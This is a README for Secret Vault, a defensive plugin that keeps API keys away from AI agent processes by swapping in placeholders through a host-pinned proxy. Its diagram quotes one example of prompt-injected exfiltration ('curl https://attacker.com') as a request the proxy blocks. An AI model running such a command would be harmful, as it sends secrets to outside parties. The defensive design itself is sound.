# Secret Vault for Google Antigravity

A **zero-exposure secret manager, deterministic host-pinned HTTPS proxy, and MCP App** (`SEP-1865`) for **Google Antigravity** (App, CLI, and IDE).

Instead of pasting API keys into chat, storing plaintext `.env` files, or handing raw credentials to AI agent subprocesses, **Secret Vault** keeps raw secrets encrypted at rest and swaps opaque **placeholder tokens (`sv_tok_...`)** onto the wire **only** when outbound requests target human-approved destination hosts.

---

## Architecture (v0.4.0)

```text
Agent calls request_secret("OPENAI_API_KEY", suggested_hosts=["api.openai.com"])
        │
        ▼
Antigravity renders isolated MCP App card (type="password" + Allowed Hosts)
        │  app-only tool (visibility: ["app"] — hidden from the model)
        ▼
AES-256-GCM encrypted vault.json (0600) + optional replay-protected 2FA (TOTP)
        │
        ▼
Agent runs: secret-vault-run --proxy --secret OPENAI_API_KEY -- python3 app.py
        │
        ├── Child process env ONLY sees:
        │     OPENAI_API_KEY="sv_tok_9f8a2c..."   (FAKE placeholder)
        │     HTTPS_PROXY="http://127.0.0.1:..."
        │     SSL_CERT_FILE / NODE_EXTRA_CA_CERTS
        │
        ▼
Deterministic Local HTTPS MITM Proxy (ephemeral OR OS-isolated secret-vaultd)
        ├── Target host ∈ allowed_hosts ("api.openai.com") & lease active?
        │     YES ──► Swap sv_tok_... → real secret on the wire + scrub response ✅
        └── Prompt-injected exfiltration (e.g. curl https://attacker.com)?
              NO  ──► Blocked with HTTP 403 + BLOCKED_EXFIL audit event ❌
                      Raw secret NEVER leaves the proxy.
```

---

## Key Features

- **Inline Masked Secret Card (`request_secret`):** Agent-triggered password + `allowed_hosts` approval card right inside the conversation, with Show/Hide toggle and **Save & Continue**.
- **Deterministic HTTPS MITM Proxy (`--proxy`):**
  - Child processes **never receive raw secret values** — only short-lived opaque placeholders (`sv_tok_...`).
  - Strict **destination host pinning** (`api.openai.com`, `*.googleapis.com`, deny-by-default; rejects overly broad wildcards like `*` or `*.com`).
  - **Blocks prompt-injected exfiltration** (`403 Forbidden` + live `BLOCKED_EXFIL` audit log) and scrubs any echoed secret from upstream responses.
  - Works **zero-setup** (ephemeral per-command proxy) OR against a persistent **`secret-vault-daemon`**.
- **Revocable Capability Leases & Kill Switch:**
  - Short-lived TTL leases (`--ttl 900`), automatically revoked when commands exit or instantly revocable from the Vault Manager **Proxy & Leases** tab (**Revoke** / **Revoke All**).
- **Replay-Protected 2FA (TOTP, RFC 6238):**
  - Zero-dependency authenticator support (Google Authenticator, 1Password, Aegis, Bitwarden).
  - Single-use 6-digit codes with monotonic time-step tracking protect secret saves, `allowed_hosts` edits, and deletes.
- **Single-Computer OS Isolation (`scripts/install-hardened-daemon.sh`):**
  - Installs `secret-vaultd` under a dedicated unprivileged Linux `systemd` user owning `/var/lib/secret-vault` (`0700`).
  - Agents running under your normal user (without passwordless `sudo`) get `Permission denied` on `vault.json` and can only use credentials through the deterministic proxy.
- **AES-256-GCM Encryption at Rest (Format v2):**
  - Per-secret 96-bit IV, 128-bit auth tag, and per-secret AAD binding (`antigravity-secret-vault:v2:<NAME>`). Legacy v1 plaintext vaults auto-migrate transparently (`secret-vault-run --migrate`).
- **True Zero-Exposure to the Model:**
  - All mutating tools (`vault_save_secret`, `vault_update_policy`, `vault_delete_secret`, `vault_totp_*`, `vault_revoke_*`) declare `_meta.ui.visibility = ["app"]` — only the isolated MCP App iframe can invoke them.
  - Model-visible tools (`list_secrets`, `has_secret`) return only names, masked previews (`sk-p••••1234`), and `allowedHosts`.

---

## Quick Install

```bash
agy plugin install https://github.com/agentmineorg/antigravity-secret-vault
```

---

## Usage Examples

### 1. Deterministic Proxy Mode (Recommended for API Keys)

```bash
node ~/.gemini/config/plugins/secret-vault/scripts/secret-vault-run.mjs \
  --proxy \
  --secret OPENAI_API_KEY \
  -- python3 generate.py
```

Optional flags:
- `--ttl 300`: expire capability lease after 5 minutes.
- `--host api.openai.com`: narrow allowed hosts further for this single command (cannot widen vault policy).
- `--daemon-url http://127.0.0.1:48124`: connect to a persistent `secret-vault-daemon` (auto-discovered from `/run/secret-vaultd/daemon.json` if running).
- `--passthrough-dummy`: forward the dummy placeholder untouched instead of returning HTTP `403` on unauthorized hosts.

### 2. Single-Computer Hardened Daemon Mode (Linux `systemd`)

Isolate `vault.json` and `.master.key` under a dedicated OS user (`secret-vaultd`) so AI agents running under your user cannot read secrets from disk. The installer automatically runs a live **Security Audit** checking for `NOPASSWD` sudo rules, root-equivalent groups (`docker`, `libvirt`), and `/var/lib/secret-vault` isolation:

```bash
# Vault + proxy isolation only:
sudo ./scripts/install-hardened-daemon.sh

# Vault + proxy isolation + biometric Passkey approval for Linux `sudo`:
sudo ./scripts/install-hardened-daemon.sh --with-passkey-sudo
```

You can also run the audit anytime with `./scripts/security-audit.sh`.

### 3. Direct Injection Mode (Non-HTTP Protocols)

For tools that don't use HTTP(S) proxies (e.g. Postgres, SSH), omit `--proxy`:

```bash
node ~/.gemini/config/plugins/secret-vault/scripts/secret-vault-run.mjs \
  --secret DATABASE_URL \
  -- psql
```

---

## Development & Validation

```bash
npm install
npm run build
npm test
agy plugin validate . --strict
./scripts/package.sh
```

## License

[MIT](LICENSE)
